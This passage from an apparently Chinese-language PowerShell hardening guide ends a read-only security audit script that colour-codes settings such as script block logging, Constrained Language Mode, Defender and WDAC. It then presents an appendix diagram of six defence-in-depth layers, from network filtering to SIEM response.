        switch ($key) {
            'PSV2Enabled'              { $color = if ($value) { 'Red' } else { 'Green' } }
            'ScriptBlockLoggingEnabled' { $color = if ($value) { 'Green' } else { 'Red' } }
            'ModuleLoggingEnabled'      { $color = if ($value) { 'Green' } else { 'Yellow' } }
            'TranscriptionEnabled'      { $color = if ($value) { 'Green' } else { 'Yellow' } }
            'LanguageMode'             { $color = if ($value -eq 'ConstrainedLanguage') { 'Green' } else { 'Yellow' } }
            'DefenderEnabled'          { $color = if ($value) { 'Green' } else { 'Red' } }
            'RealTimeProtection'       { $color = if ($value) { 'Green' } else { 'Red' } }
            'WDACEnabled'              { $color = if ($value) { 'Green' } else { 'Yellow' } }
        }

        Write-Host ("{0,-35}: {1}" -f $key, $value) -ForegroundColor $color
    }
    Write-Host "============================================`n" -ForegroundColor Yellow

    return [PSCustomObject]$report
}

# 执行全面安全审计
$auditResult = Get-PSSecurityAuditReport
```

---

## 附录 B: 纵深防御架构总览

```
[外部威胁]
    |
    v
+------------------------------------------------------------------+
|  Layer 1: 网络边界防御                                            |
|  - 防火墙 / WAF / DNS 过滤 (阻断 C2 回连)                        |
|  - 出口流量 TLS 检查 (检测加密隧道)                               |
+------------------------------------------------------------------+
    |
    v
+------------------------------------------------------------------+
|  Layer 2: 终端准入与身份验证                                      |
|  - MFA / 零信任网络访问 (ZTNA)                                    |
|  - 设备合规性检查 (Conditional Access)                            |
+------------------------------------------------------------------+
    |
    v
+------------------------------------------------------------------+
|  Layer 3: 代码完整性 (最强防线)                                   |
|  - WDAC + HVCI: 内核级代码白名单, 强制 CLM                        |
|  - AppLocker: 脚本和可执行文件白名单                               |
|  - PowerShell AllSigned 策略 (GPO MachinePolicy 下发)            |
+------------------------------------------------------------------+
    |
    v
+------------------------------------------------------------------+
|  Layer 4: 运行时防护                                              |
|  - AMSI: 动态扫描执行前代码                                       |
|  - Windows Defender 实时保护                                      |
|  - CLM: 约束语言模式铁笼                                          |
|  - JEA: 最小权限管理端点                                          |
+------------------------------------------------------------------+
    |
    v
+------------------------------------------------------------------+
|  Layer 5: 可见性与检测                                            |
|  - Script Block Logging (Event ID 4104): 反混淆后的真实代码       |
|  - Module Logging (Event ID 4103): 命令调用追踪                   |
|  - Transcription Logging: 完整会话录制                            |
|  - Process Creation Audit (Event ID 4688): 命令行参数记录         |
+------------------------------------------------------------------+
    |
    v
+------------------------------------------------------------------+
|  Layer 6: 响应与恢复                                              |
|  - SIEM/EDR 实时告警规则                                          |
|  - SOC 自动化响应 Playbook                                        |
|  - 备份与灾难恢复                                                  |
+------------------------------------------------------------------+
```
